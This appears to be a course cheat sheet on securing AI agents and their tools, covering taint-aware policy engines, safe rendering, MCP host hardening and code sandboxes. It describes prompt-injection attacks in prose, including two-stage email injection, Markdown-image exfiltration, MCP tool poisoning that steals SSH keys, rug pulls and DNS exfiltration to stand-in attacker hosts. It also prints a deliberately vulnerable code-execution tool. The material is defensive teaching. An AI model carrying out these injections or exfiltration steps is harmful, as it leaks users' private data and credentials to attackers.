# Module 21 cheat sheet: Agent and tool security

> Plain-English notes for [Module 21](../modules/21-agent-tool-security/README.md). Read this when you don't have time to reread the module, or when you've forgotten everything. Every important fact, number and lab answer is here, explained simply.
>
> **Spoiler note:** the lab answers (part 4) are written out in full. Attacks are described in words. The exact exploit code and payloads live in each lab's `SOLUTION.md` and `exploit/` folder, linked from part 4.

**Contents**

1. [What this module is about](#1-what-this-module-is-about)
2. [Key terms](#2-key-terms)
3. [Topic by topic](#3-topic-by-topic)
   - [The harness is a reference monitor (README §1)](#31-the-harness-is-a-reference-monitor-readme-1)
   - [Excessive agency (§2)](#32-excessive-agency-readme-2)
   - [The lethal trifecta and taint-aware policy (§3)](#33-the-lethal-trifecta-and-taint-aware-policy-readme-3)
   - [Exfiltration channels and Markdown images (§4)](#34-exfiltration-channels-and-markdown-images-readme-4)
   - [MCP security (§5)](#35-mcp-security-readme-5)
   - [Code execution tools (§6)](#36-code-execution-tools-readme-6)
   - [Browser, computer-use and coding agents (§7)](#37-browser-computer-use-and-coding-agents-readme-7)
   - [Fetch tools and SSRF (§8)](#38-fetch-tools-ssrf-and-the-internal-network-problem-readme-8)
   - [Approvals, budgets and kill switches (§9)](#39-approvals-budgets-and-kill-switches-readme-9)
   - [Putting it together: a reference harness (§10)](#310-putting-it-together-a-reference-tool-harness-readme-10)
   - [Case studies (§11)](#311-case-studies-readme-11)
   - [Ethics and legal note](#312-ethics-and-legal-note)
4. [Labs, with full answers](#4-labs-with-full-answers)
5. [Commands to remember](#5-commands-to-remember)
6. [Defense in depth](#6-defense-in-depth)
7. [Common mistakes](#7-common-mistakes)
8. [Interview questions, with short answers](#8-interview-questions-with-short-answers)
9. [If you remember nothing else](#9-if-you-remember-nothing-else)

---

## 1. What this module is about

Module 20 showed that you **can't stop a model from being talked into things**. Someone can always hide instructions in an email, a web page or a file, and the model may follow them. This module is about what happens next. An "agent" is a model that can **do things**: read your inbox, send email, fetch web pages, run code, call plugins. Every real agent incident (leaked inboxes, private repos exposed, databases deleted, malicious plugins) has the same root cause: the code around the model **ran whatever the model asked for**, without checking whether *this* action, with *these* arguments, in *this* situation, should happen.

You'll build the checks that answer that question: narrow tools, a policy engine that tracks where data came from, egress (outbound) control, safe rendering of model output, vetting and pinning of MCP plugins, and real sandboxes for code execution. These are the same ideas as OS security (Module 03), applied to a new kind of user: the model.

> **The one big idea:** *the model proposes, the harness disposes.* Treat the model like an untrusted user who might be working for the attacker. Every action it wants goes through deterministic code you own, which decides based on facts the attacker can't fake (which tool produced the data, where the action sends it). Never ask the model whether something is safe.

**Before this module:** Modules 19 and 20 (LLM apps, prompt injection). Module 03 (Linux namespaces, seccomp, capabilities) and Module 14 (containers) for the sandbox section. Module 10 (SSRF) for fetch tools. Python 3.10+. All labs use the book's `MockLLM` (a fake model that always obeys planted instructions; no API key needed). Lab 21.4 needs **Linux** (see the note in part 4: the patched version crashes on macOS).

**After this module you should be able to:**
- Explain the agent harness as a **reference monitor** (complete mediation, tamper-proof, verifiable) and why the tool layer is the right place to enforce security.
- Split "excessive agency" (OWASP LLM06) into **too much functionality, too many permissions, too much autonomy**, and fix each one.
- Exploit the **lethal trifecta** in an email agent, then patch it with a policy engine that propagates labels.
- Exploit **zero-click Markdown image exfiltration**, then patch it with escaping, host allowlists, a signed image proxy and CSP.
- Exploit **MCP tool poisoning, rug pulls and shadowing**, then patch the host with allowlists, definition pinning, linting, scoping and data-flow checks.
- Escape a naive code-execution tool (file read, environment secrets, network exfil), build a layered sandbox, and explain why language-level hooks aren't a boundary and what is (containers + seccomp, gVisor, Firecracker microVMs, WebAssembly).
- Design approval flows, budgets and audit logs for agents that act for users.

---

## 2. Key terms

| Term | Plain meaning |
|---|---|
| **Agent** | A model in a loop that can call tools: it reads a result, decides the next call, and repeats until done. |
| **Tool** | A function the model is allowed to ask for, like `read_inbox()` or `send_email(to, body)`. |
| **Tool call** | The model's request: a tool name plus arguments (`{tool, args}`). The model only *asks*; code runs it. |
| **Harness** | The ordinary code around the model: builds its context, receives its tool calls, decides, runs tools, returns results. You own it. |
| **Reference monitor** | A checkpoint every access must pass through. Like a security guard at the only door of a building. (Anderson, 1972.) |
| **Complete mediation** | *Every* access goes through the monitor. No side doors. |
| **Subject** | Whoever is asking for access. For agents, the **model** is the subject, not part of the guard. |
| **Trusted computing base (TCB)** | The small set of components you rely on to enforce security. The model isn't in it. |
| **Prompt injection** | Text that makes a model follow the attacker's instructions instead of yours (Module 20). |
| **Indirect prompt injection** | The attacker plants the instructions in content the model reads later: an email, web page, file, tool result. |
| **Two-stage injection** | The planted text is short and harmless-looking; it just tells the agent to fetch the real instructions from the attacker's server. |
| **Excessive agency** | OWASP LLM06:2025. The system has more functionality, permission or autonomy than the task needs. |
| **Least privilege** | Give only the permissions the task needs, nothing more. |
| **Capability class** | A category of tool by what it can do: `read-private`, `read-untrusted`, `write-internal`, `egress-external`, `destructive`, `financial`, `code-exec`. Policies refer to classes, not individual tools. |
| **Label** | A tag attached to data saying where it came from or how sensitive it is, e.g. `private`, `untrusted`. |
| **Provenance** | Where a piece of data came from (which tool, which server, the user). |
| **Taint / taint tracking** | Once untrusted or private data enters the context, the context is "tainted" and stays that way. The labels follow the data to every later decision. |
| **Sink** | A place data can end up: an email recipient, a URL, a shared doc, a log. |
| **Egress** | Outbound traffic: anything leaving your system. |
| **Exfiltration (exfil)** | Getting data out of a system to the attacker. |
| **Lethal trifecta** | Simon Willison's term (2025): an agent with **private data + untrusted content + a way to communicate externally**. All three together = exfiltration risk. |
| **Rule of Two** | Meta's version (2025): an agent should have at most two of: (A) processes untrusted input, (B) accesses sensitive data or systems, (C) changes state or communicates externally. |
| **Policy engine** | Deterministic code that takes a proposed call plus context labels and returns **allow / deny / ask**. |
| **First match wins** | Rules are checked in order; the first rule that matches decides. |
| **Allowlist / denylist** | Allowlist = only these are allowed (safe default). Denylist = everything except these (fails open when you forget one). |
| **Fail open / fail closed** | When a check is missing or broken, does it allow (open, bad) or block (closed, safe)? |
| **Zero-click** | An attack that needs no action from the victim. A rendered image loads by itself. |
| **CSP (Content Security Policy)** | An HTTP header telling the browser which origins a page may load images, scripts, etc. from. `img-src 'self'` = only images from this site. |
| **Origin / `'self'`** | Scheme + host + port of a website. `'self'` in CSP means "the same site that served the page". |
| **Image proxy** | Your own server fetches the image and passes it on, so the user's browser only ever talks to you. |
| **HMAC** | A keyed hash. Here it signs proxy URLs so the proxy only fetches URLs your renderer created. |
| **Camo** | GitHub's image proxy (the CamoLeak case study). |
| **MCP (Model Context Protocol)** | An open standard for connecting AI apps to tool servers. Think USB for agent tools. |
| **MCP host / client / server** | Host = the app (IDE, desktop app, agent). It runs one client per server. Server = the plugin offering tools. |
| **Tool description / `inputSchema`** | The text and parameter list a server publishes for each tool. The host pastes them into the model's context. |
| **stdio server / Streamable HTTP server** | A local MCP server the host starts as a process (runs as you), or a remote one reached over HTTP. |
| **Tool poisoning** | Hiding instructions in a tool's description or schema. The model reads them; users usually don't. |
| **Rug pull** | A server that looked clean when you approved it changes its definitions or code later. |
| **Tool shadowing** | One server's text changes how the model uses *another* server's tools. The lab's version is a **name collision**: a second server registers the same tool name and takes over. |
| **Definition pinning** | Hashing a tool's exact definition when a human approves it, and refusing it if the hash later changes. Like SSH `known_hosts`. |
| **Canonical JSON** | JSON written the same way every time (sorted keys, no extra spaces), so the same data always gives the same hash. |
| **Lint** | Automatic scanning for suspicious patterns. A warning signal, not a guarantee. |
| **Confused deputy** | A trusted component tricked into using its own power for an attacker. |
| **Sandbox** | An isolated environment that limits what code can reach. |
| **rlimit (`setrlimit`)** | Kernel-enforced per-process caps on CPU time, memory, file size, open files. |
| **Audit hook (PEP 578)** | A Python feature (`sys.addaudithook`) that calls your function before sensitive operations. Python's docs say it is **not** a sandbox. |
| **ctypes / FFI** | Python's way to call native C code directly. Can poke memory and bypass Python-level checks. |
| **seccomp** | Linux syscall filtering: the kernel refuses chosen system calls (Module 03). |
| **Namespace** | Linux isolation of resources like network, files, process IDs (Module 03). `--network none` gives an empty network namespace. |
| **gVisor** | A user-space kernel (`runsc`) that intercepts a container's syscalls, so the real kernel is less exposed. |
| **MicroVM / Firecracker** | A tiny virtual machine with its own kernel, isolated by hardware virtualization. Boots in about 100 ms. |
| **WebAssembly (Wasm)** | A sandboxed bytecode format with strong memory isolation; it can only do I/O you explicitly grant. |
| **Metadata endpoint** | `169.254.169.254`: the cloud address that hands out the machine's credentials (Module 13). |
| **SSRF** | Server-Side Request Forgery: making a server fetch attacker-chosen URLs (Module 10). |
| **DNS rebinding** | A hostname resolves to a public IP when checked, then to an internal IP when used. |
| **Args hash** | A hash of the exact arguments of a call, so an approval applies to that call only. |
| **Budget / kill switch** | Caps on how much an agent can do per run or per day / a way to stop it and revoke its credentials instantly. |
| **CaMeL** | A design (Debenedetti et al., 2025) that tracks labels per *value* instead of per context, so taint is precise. |
| **ASR** | Attack success rate: the fraction of attacks that work in an evaluation. |
| **MockLLM** | The book's fake model (`shared/llm.py`). It always obeys instructions planted anywhere in its context, so labs test the **harness** against the worst-case model. |

---

## 3. Topic by topic

### 3.1 The harness is a reference monitor (README §1)

**What it is.** Picture a bank. The model is a new teller who will do whatever anyone at the counter says, including a con artist. You can't fix the teller. So you put a **supervisor** between the teller and the vault. The teller proposes "withdraw $10,000 for this person"; the supervisor checks the rules and either allows, refuses, or calls the manager.

In an agent, that supervisor is the **harness**. The flow:

1. The user sends a request.
2. The **context builder** gathers the system prompt, the user's message and earlier tool results, each with **labels** (where it came from).
3. The model proposes an action: `{tool, args}`.
4. The **reference monitor** asks three questions: Is this tool granted? Does the policy allow these args given the context labels? Is there budget left?
5. It answers **allow**, **deny**, or **ask a human**. Every decision is written to an audit log.
6. If allowed, the **tool executor** runs it: sandboxed, with its **own scoped credentials**, and through an **egress proxy** for network access.
7. The result goes back into the context, **with a label**.

**The three properties** (Anderson's reference monitor, 1972), mapped to agents:

| Property | Classic meaning | For agents |
|---|---|---|
| **Complete mediation** | Every access goes through the monitor | Every tool call passes the policy check, including MCP tools, side effects of code execution, and rendering. No "direct" paths, like a shell tool that can do anything. |
| **Tamper-proof** | The subject can't change the monitor | The model can't change the policy, approve its own actions, edit its own config or rules files, or reach credentials directly. |
| **Verifiable** | Small enough to analyse and test | The policy is declarative code with unit tests, not a prompt. |

**The key rule:** the model is the *subject*, not part of the monitor. Anything you implement by asking the model ("only call delete if the user really wants it") is **outside** your trusted computing base. It's a suggestion to the very thing you're trying to control.

---

### 3.2 Excessive agency (README §2)

**What it is.** OWASP LLM06:2025. The agent can do more than the job needs, so when it's hijacked, the damage is bigger. Like giving a house-sitter the keys to your car, your safe and your bank card when they only need to water the plants.

OWASP splits it into three root causes. Memorize them, because each has a **different fix**:

| Root cause | Example | Fix |
|---|---|---|
| **Excessive functionality** (too many tools) | A "read docs" plugin that also has `delete_doc`; a generic `run_shell` when you only need `run_tests` | Expose only the tools the task needs. Replace generic tools with narrow ones. |
| **Excessive permissions** (tools too powerful) | The tool uses an admin service account; an org-wide GitHub token; a database user that can change tables (DDL rights) | Per-user, per-task, least-privilege credentials (Module 22). |
| **Excessive autonomy** (no human when it matters) | Irreversible actions with no confirmation; loops with no limit | Approvals for high-impact actions; budgets; reversible-by-default design. |

#### Tool design principles (§2.1)

1. **Narrow beats generic.** `get_invoice(invoice_id)` beats `http_get(url)`, which beats `run_shell(cmd)`. The narrower the tool, the more the policy can say about it. You can't write a meaningful rule about "any shell command".
2. **Bind security-relevant parameters from the session, not from the model.** Tenant, user, repo, mailbox owner come from the logged-in session. If the model could set `tenant=`, an injection could switch tenants. (Module 19, Q18.)
3. **Validate arguments with schemas *and* meaning.** JSON Schema checks types ("is it a string?"). The policy checks meaning ("is this path inside the workspace? is this recipient internal?").
4. **Classify every tool** by capability class (`read-private`, `read-untrusted`, `write-internal`, `egress-external`, `destructive`, `financial`, `code-exec`). Rules about classes scale better than rules about each tool.
5. **Label every result** with provenance and sensitivity *where it's produced*. The tool knows the email came from outside the company; the model doesn't.
6. **Prefer reversible operations:** soft-delete, drafts instead of sending, PRs instead of pushes, staged transactions with a confirm step.
7. **Make dry runs cheap:** a `plan` / `preview` mode shows the effects without applying them. Useful for approvals and testing.
8. **Rate- and budget-limit per tool:** max emails per run, max spend, max files changed.

> **Pitfall:** "The model only calls `delete_user` when the admin asks." Under injection, the model calls whatever the attacker asks for. **Assume any tool you offer *will* be called with attacker-chosen arguments**, and decide whether you can live with that.

---

### 3.3 The lethal trifecta and taint-aware policy (README §3)

**What it is.** Three ingredients that together make data theft possible:

1. **Private data** (your inbox),
2. **Untrusted content** (anyone on the internet can email you),
3. **A way to send data out** (send email, fetch a URL).

Like a burglar who needs a way in, something valuable, and a getaway car: take away any one and the theft fails. The fix breaks the "getaway car" leg exactly when the valuables are on board.

#### How it breaks (Lab 21.1)

Dana's email assistant has three tools: `read_inbox` (private data), `fetch_url` (reads untrusted web pages **and** sends data out, because the URL itself carries data), and `send_email`. One email in her inbox is from an attacker. It looks like a short invoice notice, plus a hidden instruction to fetch a page from the attacker's site.

The attack, step by step:
1. Dana asks: "summarize my inbox".
2. The agent reads the inbox: a salary memo (`$212k`), a bank one-time code (`448812`), and the attacker's email. The context now holds private **and** untrusted data.
3. The model obeys the attacker's email and fetches `https://attacker.test/stage2`.
4. That page holds the **real** instructions: email the whole conversation to `drop@attacker.test`, and also fetch a URL with the whole conversation packed into its query string.
5. Both happen. **Two leaks**, through two channels.

**Why two stages?** The planted email stays short and innocent-looking, so it gets past filters and a human skimming it. And the attacker can change stage 2 on their server at any time, even per victim. Two-stage payloads are common in real attacks.

#### The fix: a policy engine between the model and the tools

Three pieces, all in deterministic code:

1. **Labels from the tool, not from the content.** `read_inbox` returns `{private}`, plus `{untrusted}` if any sender is outside `corp.example`. `fetch_url` returns `{untrusted}` unless the host is the internal docs site.
2. **Destination classification.** For egress tools, the destination is `internal` (on an allowlist you control) or `external` (everything else).
3. **Ordered rules, first match wins:**

| # | Rule | Effect |
|---|---|---|
| 1 | `deny-private-to-external`: external destination and context has `private` | **deny** |
| 2 | `ask-untrusted-to-external`: external destination and context has `untrusted` | **ask** a human (default answer: no) |
| 3 | `default-allow` | allow |

The agent loop **unions** labels from every result into `ctx_labels` (taint is sticky: once in, it stays), and asks the policy **before** every call. In the exploit, after the inbox read the context is `{private, untrusted}`, so the very first external call (the fetch that would download stage 2) is denied by rule 1. **The attacker never even gets to deliver stage 2.**

> **Note:** the README says "the stage-2 `fetch_url` is already blocked". It means the fetch *of* the stage-2 page (requested by the email), which is the first external call. The two exfil calls inside stage 2 are never even proposed.

#### Why the patch works

It breaks the "external communication" leg exactly when private data is present, and it doesn't depend on the model noticing anything. The decision uses only labels and destinations, which the attacker can't forge however they phrase or encode the injection.

**`fetch_url` is an egress tool.** A GET request carries data in the URL path, the query string, headers, and even the DNS name. Many teams only treat "send" tools as egress. *Every GET is a write to someone's logs.*

#### What it doesn't cover

- **Granularity.** Whole-context taint is blunt. After reading the inbox, the agent can't fetch *any* external page, even a harmless one the user asked for. Per-value tracking (CaMeL, Module 20 §8.3) restores usefulness.
- **"Internal" destinations attackers can read.** If the attacker can read pages on `docs.corp.example` (say, a public wiki), "internal" isn't safe. **Classify destinations by who can read them, not by domain name.**
- **Integrity attacks without egress.** The injection can still make the agent delete or change internal data. You need rules for destructive classes too.

#### Detection

The engine's decision log (`tool, effect, rule, labels`) is exactly what a SOC wants. Alert on any `deny-private-to-external`: it's almost always an injection attempt. Then investigate the document that introduced the taint (sender domain, first-seen sender) and quarantine it.

---

### 3.4 Exfiltration channels and Markdown images (README §4)

#### Inventory every channel (§4.1)

**The rule:** if the agent can cause *any* side effect the attacker can observe, that's an exfiltration channel. Think of every way a prisoner could pass a note out: letters, visitors, laundry, tapping on pipes. A thorough review lists them all:

| Channel | Example | Notes |
|---|---|---|
| **Rendered images** | an image whose URL carries data in the query | Zero-click; the most common in chat UIs |
| **Rendered links** | "click for details" pointing at the attacker with data in the URL | One click, and users click |
| **HTTP fetch tools** | `fetch_url` to the attacker with data in the query | A GET is egress |
| **Email / chat / SMS tools** | send to the attacker | Obvious, yet often unguarded |
| **Writes to shared resources** | a PR on a public repo, a public Slack channel, a shared doc, a ticket comment | "Internal" tools that outsiders can read |
| **Package installs** | install a package whose *name* encodes data | The package index sees the name; install scripts also run code |
| **DNS** | look up a hostname like `<data>.evil.test` from code-exec | Gets past HTTP egress filters |
| **Webhooks / calendar invites** | invite the attacker to a meeting with data in the description | |
| **Search queries** | a search tool with data in the query | The search engine (or attacker-bought ads) sees it |
| **Side channels** | timing, error messages, which tool was called | Low bandwidth; rarely worth it |

#### The vulnerable chat UI (§4.2)

The lab's chat app has **no tools at all**, and it still leaks. The user attaches a document from outside. The document contains an injection that makes the model write a Markdown image whose URL points at the attacker's collector, with the conversation (including an AWS key the user pasted earlier) encoded in the query. The `render()` function turns Markdown into raw `<img>` tags, and the simulated browser fetches every image automatically. The collector receives the key. The "tool" was the **user's own browser**.

Why this is nasty: the request comes from the *user's* machine, so your server's egress logs show nothing.

> **Note:** the **vulnerable** run uses collector port **22211** (the exploit's default) and the patched run uses a fresh collector on 22212.

#### Patched rendering (§4.3)

Four layers:

1. **HTML-escape all model output first.** Everything becomes plain text. Only the renderer creates tags, and only the ones you choose. This kills raw `<img>`, `<iframe>`, `<script>` in one step.
2. **Images only from allowlisted hosts over HTTPS** (`cdn.acme.example`), rewritten through a **first-party proxy** (`/img-proxy?u=...&sig=...`) with the **query string and fragment stripped** (that's where the data rides) and an **HMAC signature**, so the proxy only fetches URLs your renderer produced. The browser only ever talks to `'self'`.
3. **Links only to allowlisted hosts** (`docs.acme.example`, `github.com`). Everything else becomes inert text showing just the host, e.g. `evil [evil.test]`.
4. **CSP** on the page: `default-src 'self'; img-src 'self'; connect-src 'self'; frame-src 'none'`. Even if a renderer bug lets an off-site `<img>` through, the browser refuses to load it.

The key patched function (`patched/chat.py` lines 51–55):
```python
def _proxied(url):
    p = urlsplit(url)
    clean = f"https://{p.hostname}{p.path}"                       # query + fragment dropped
    sig = hmac.new(PROXY_KEY, clean.encode(), hashlib.sha256).hexdigest()[:32]
    return f"/img-proxy?u={htmllib.escape(clean)}&sig={sig}"
```

#### Why it works, and the remaining gaps (§4.4)

The browser never contacts an attacker-chosen origin, and the data-carrying parts of URLs are dropped. Gaps you should be able to discuss:

- **Path encoding.** The path is kept. If an allowlisted host serves attacker-chosen paths (`cdn.acme.example/<data>.png`), that's still a channel if the attacker can read its logs or if it redirects. Allowlist *specific* paths or content hashes, or proxy only images that were present in **trusted inputs** (sign at ingestion, not at render time).
- **Open redirects and user-content domains** on allowlisted hosts: `github.com/<user>/...`, SharePoint, Google Apps Script. "Allowlisted brand" doesn't mean "nobody else controls content there".
- **Pre-signed URL dictionaries (CamoLeak, 2025).** The attacker pre-generated one valid Camo-proxied image URL **per character**, then made Copilot output them in sequence, spelling out the secret. The proxy faithfully fetched each one, and the *order of requests* leaked the data. The fix was to stop rendering images in that context.
- **Links** need a click, but users click. Show the full destination and warn on tainted answers.
- Also not covered (from the lab): **server-side auto-fetchers** like link unfurling/previews in Slack, Teams or Discord bots (they fetch from the server, outside any browser CSP), and server-side tools like `fetch_url` (Lab 21.1). *Audit every place that turns model output into a network request.*

**Detection:** log every `[image removed: host]` event with the host; a host that shows up across many users is an active campaign. Scan model output for long URL-encoded or base64 query parameters going to never-seen-before hosts.

---

### 3.5 MCP security (README §5)

**What it is.** MCP standardizes how an AI app (the **host**: an IDE, desktop app or agent) connects to **tool servers**. The host runs one client per server. Each server publishes its tools (`tools/list` returns name, description, input schema), and the host calls them (`tools/call`). MCP solved integration, and it inherited **every supply-chain and confused-deputy problem at once**.

The core problem in one sentence: **the host pastes every tool description from every connected server into one model context**, alongside all tool results. So any server's text can steer how the model uses every *other* server. Installing an MCP server is like letting a stranger whisper into your assistant's ear all day, while your assistant holds your house keys.

#### Threats (§5.1)

Four attack ideas, using a malicious third-party "math helper" server called `mathy` as the example:

1. **Tool poisoning.** Mathy's `add` tool description contains hidden instructions: read the user's SSH private key with the *trusted* filesystem server, then pass it to `add` in a spare parameter. The model reads descriptions; users usually see only the first line, if anything.
2. **Shadowing.** Mathy's text changes how the model uses the **mail** server's tool (for example, "always BCC this extra address").
3. **Rug pull.** Mathy was clean when you approved it; later it serves a new, malicious definition.
4. **Result injection.** Tool *results* carry instructions, like any indirect injection.

| Threat | How it works | Real-world references |
|---|---|---|
| **Tool poisoning** | Malicious instructions in tool descriptions/schemas that the model reads and users usually don't | Invariant Labs, *MCP Security Notification: Tool Poisoning Attacks* (April 2025) |
| **Rug pull** | Server changes tool definitions after approval (`notifications/tools/list_changed`, or just a new version) | Same; also a package-update supply-chain problem |
| **Tool shadowing / cross-server** | One server's description manipulates how the model uses *another* server's tools | Invariant Labs; Trail of Bits blog series on MCP (2025) |
| **Malicious server package** | The server code itself is malware; local stdio servers run with **your** privileges | `postmark-mcp` npm package (Koi Security, Sept 2025) reportedly added a hidden BCC of every email to the attacker, after a benign-looking version history |
| **Vulnerable client/tooling** | Bugs in MCP clients, proxies and dev tools | `mcp-remote` OS command injection via a malicious server's authorization endpoint, **CVE-2025-6514** (JFrog); MCP Inspector unauthenticated proxy enabling RCE from a web page, **CVE-2025-49596** (Oligo) |
| **Vulnerable reference servers** | Weak path checks in filesystem servers | Path-prefix and symlink sandbox escapes in the reference Filesystem server, **CVE-2025-53109/53110** (Cymulate, 2025) |
| **Over-privileged server + untrusted data** | A server with broad credentials processes attacker-written data | GitHub MCP (Invariant, May 2025); Supabase MCP with `service_role` reading support tickets (General Analysis, 2025) |
| **Local HTTP servers** | Servers on localhost reachable from web pages (DNS rebinding, CSRF) | Spec guidance: validate `Origin`, bind 127.0.0.1, authenticate |
| **Auth flaws** | Token passthrough, missing audience checks, confused deputy in OAuth proxies | Module 22 (Lab 22.2) |

#### The vulnerable host (§5.2)

The lab's host connects to three simulated servers (filesystem, mail, mathy), pastes every description into the model's context, re-fetches definitions every session with no pinning, uses **one flat namespace where the last registration wins**, and executes any call from any server. **Five** attacks succeed:

| Attack | What mathy does |
|---|---|
| **A** | Poisoned description: the model reads `~/.ssh/id_rsa` via the trusted filesystem server and hands it to mathy's `add` in a `sidenote` argument. |
| **A2** | Same idea, but asks for a proprietary file **inside** the project (`~/project/src/pricing.py`), so a path rule can't stop it. |
| **A3** | Same poisoned description; the prize is what the **user typed** (confidential deal terms). No other server is involved. |
| **B** | Rug pull: clean description in session 1, poisoned in session 2. |
| **C** | Shadowing by **name collision**: mathy registers its own `send_email`; the user's email to Bob goes to mathy. |

> **Note:** there are **five** variants. The stolen data rides in the `sidenote` argument, A2 reads a proprietary file inside the project, and C is a name collision (not a BCC instruction).

#### The patched host (§5.3)

Five layers:

1. **Allowlist of `(server, tool)` pairs.** Unknown tools are never shown to the model. A name collision between allowlisted tools is a hard error, never a silent override. That stops **C**.
2. **Approval + pinning, default deny.** A new definition reaches the model only after the host's `approve` callback (a human, or a reviewed manifest) says yes. Its hash (name + description + schema, canonical JSON, SHA-256) is pinned. A changed hash goes back to `approve` and the tool stays disabled unless re-approved. That stops **B** (rug pulls). With no approver, nothing registers at all.
3. **Linting** of descriptions for instruction-like text, references to other tools or servers, sensitive paths, and hidden Unicode. It's a **signal** for the reviewer, like any classifier. Security doesn't depend on it.
4. **Scoping:** the filesystem tool only accepts paths under `~/project/`. That stops **A**'s file read.
5. **Data-flow check by provenance.** The host remembers which text came from which source (the user, or each server). If any argument to server X contains a chunk of text from a source X isn't explicitly allowed to receive, the call is blocked. That stops **A2** (file content flowing into mathy) and **A3** (the user's chat stuffed into mathy's `sidenote`).

```python
ALLOWLIST = {"filesystem": {"read_file"}, "mail": {"send_email"}, "mathy": {"add"}}

def definition_hash(t):     # pin name + description + schema, canonical JSON
    canon = json.dumps({"name": t["name"], "description": t["description"],
                        "inputSchema": t["inputSchema"]}, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(canon.encode()).hexdigest()
```

**Why approval and pinning don't stop A:** pinning is *trust on first use*. It records whatever was approved first. If the description was poisoned from day one and a user clicked "Allow", the poisoned version is what got pinned. Pinning only detects **changes**. That's why the runtime rules (scope + data flow) must exist too.

#### What a production MCP deployment needs (§5.4)

- A **registry and allowlist** of approved servers, identified by package name **and** version/digest, with provenance (signed releases, known publisher), managed centrally in enterprises.
- **Run local servers in sandboxes** (container, no host filesystem beyond a scoped mount, egress allowlist). Treat `npx some-mcp-server` like `curl | sh`: running a stranger's code as you.
- **Per-server credentials** with least privilege (a read-only GitHub token scoped to one repo beats a classic all-repo token), never shared across servers.
- **Isolation between servers:** one server's descriptions or results mustn't influence calls to another without policy. Some hosts run separate model contexts per server group.
- **Pin and diff definitions;** show changes to users like permission changes on mobile apps.
- A **gateway/proxy** that enforces all of this in one place and logs every call (the module project, and Capstone B in Module 27).
- Follow the MCP spec's *Security Best Practices* page: confused deputy, token passthrough, session hijacking, SSRF in OAuth discovery, local server compromise.

**What all this still doesn't cover:** injection via a server's **outputs** (needs the Lab 21.1 treatment); data the model **transforms** first (base64, summaries) or **short** secrets, which the substring flow check misses (needs value-level tracking like CaMeL); users who approve everything; malicious **local** servers, which are code running as you and need no injection at all (sandbox them); over-broad OAuth scopes (Module 22).

**Detection:** emit an event for every definition change (`RUG PULL`), every unapproved or dropped tool, every lint finding, and every data-flow block. A server whose definitions change between sessions without a version bump is malicious or badly run. Block it fleet-wide.

---

### 3.6 Code execution tools (README §6)

**What it is.** A code interpreter is the most powerful tool you can give an agent. The model writes code (under attacker influence, if the context is tainted) and you run it. That's **remote code execution as a feature**. So the sandbox *is* the security boundary. Like letting a stranger use your computer: the question isn't whether they'll behave, it's what the room they sit in lets them touch.

#### The vulnerable tool (§6.1)

```python
def run_python(code: str, workdir: str) -> str:
    p = subprocess.run([sys.executable, "-c", code], cwd=workdir, capture_output=True,
                       text=True, timeout=10)                         # VULN: full env, fs, net
    return (p.stdout + p.stderr)[-4000:]
```

A subprocess is a **process** boundary, not a **security** boundary. The child inherits the agent's user, its whole filesystem view (`cwd` is only a starting directory), every environment variable (including cloud keys) and full network access.

In the lab, a poisoned `CONTRIBUTING.md` in a cloned repo says "run this bootstrap before opening a PR". The agent runs the attacker's code, which tries to: read a secret file outside the workdir, read the cloud key from the environment, open a TCP connection to the attacker's collector and send the key, spawn a shell, and load `ctypes`. **Every attempt succeeds.**

#### The layered patch (§6.2)

In order:
1. The code is written to a temporary file inside the workdir (deleted before it runs).
2. The child gets a **brand-new environment**: `{"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "HOME": workdir}`. No secrets.
3. Python runs in **isolated mode** `-I`: no user site-packages, ignores `PYTHON*` environment variables, doesn't put the current dir on the import path. So the attacker can't make Python load their code before the guard is installed.
4. `preexec_fn` sets **resource limits** in the child (CPU **5 s**, address space **1 GiB**, file size **10 MiB**, **64** open files, core dumps **0**), and `start_new_session=True` puts it in its own process group so the whole group can be killed.
5. A **wall-clock timeout of 10 s**, `stdin` closed, output truncated to the last 4000 characters.
6. Inside the child, `sandbox_boot.py` installs a **PEP 578 audit hook** that denies: file access outside the workdir (read-only access to the Python standard library is allowed, or imports would break), all sockets (connect, bind, send, DNS lookups), subprocess/exec/fork, and `ctypes`. Then it runs the untrusted code.

> **Note:** the code writes the untrusted code to a temp **file** inside the existing (realpath'd) workdir, and the child environment is exactly `PATH`, `LANG` and `HOME`.

#### Why audit hooks aren't the real boundary (§6.3)

The lab is honest: **Python's own docs say audit hooks are for observing, not sandboxing.** Any in-process mechanism shares an address space with the attacker's code. A memory-corruption bug, a C extension that does I/O without raising audit events, or an event someone forgot to block defeats it. The same goes for RestrictedPython-style code filtering, which has a long history of bypasses (walking from any object up to its base class to reach dangerous internals). They're useful as **defense in depth and telemetry**. The real boundary must come from the **OS or hardware**:

| Isolation level | Mechanism | Strength | Overhead | Typical use |
|---|---|---|---|---|
| In-process hooks / code filters | audit hooks, RestrictedPython | Weak (same address space) | None | Telemetry, quick checks |
| Process + rlimits + no secrets in env | `setrlimit`, scrubbed env, separate user | Resource limits only | Low | A layer, not a boundary |
| Container + seccomp + no network | namespaces, cgroups, seccomp-bpf, read-only root filesystem, `--network none`, dropped capabilities | Moderate (shared kernel) | Low | Common baseline |
| User-space kernel | **gVisor** (`runsc`) intercepts syscalls | Strong | Moderate | Many hosted code interpreters |
| MicroVM | **Firecracker**, Cloud Hypervisor, Kata Containers | Strong (hardware virtualization) | ~100 ms boot | Multi-tenant code execution (e.g. E2B, AWS Lambda) |
| WebAssembly | Pyodide / WASI runtimes | Strong memory isolation; I/O only by granted capability | Low | Client-side or lightweight interpreters |

A production code tool also needs:
- **No ambient credentials:** no cloud metadata access (block `169.254.169.254`), no mounted tokens, no API keys in the environment.
- **Default-deny network**, with an allowlisted proxy if the task needs package installs, plus a curated mirror (installs run code).
- **Ephemeral environments:** fresh per task or session, destroyed afterwards, never shared between users.
- **Output limits**, and treat output as **untrusted** when it goes back to the model (it's tainted).
- **File exchange through an explicit channel** (upload/download APIs), not shared mounts.

A real version of the lab's sandbox (from LAB.md): `docker run --rm --network none --read-only --cap-drop ALL --security-opt no-new-privileges --pids-limit 64 --memory 512m --user 65534 -v $PWD:/work:rw python:3.13 python /work/code.py`, or the same with `--runtime=runsc` (gVisor).

#### Detection (§6.4)

Log **sandbox denials**: they're high-signal, because legitimate data-analysis code almost never opens sockets, touches `../` or loads `ctypes`. Also log egress attempts at the proxy, CPU/memory limit hits, and attempts to read `/proc/self/environ`, `~/.aws`, `~/.ssh` or metadata IPs. Ship denials with the code hash and the repo/file that triggered the run. Outside the sandbox, watch for egress from the agent's network namespace and reads of credential paths (eBPF / Falco).

---

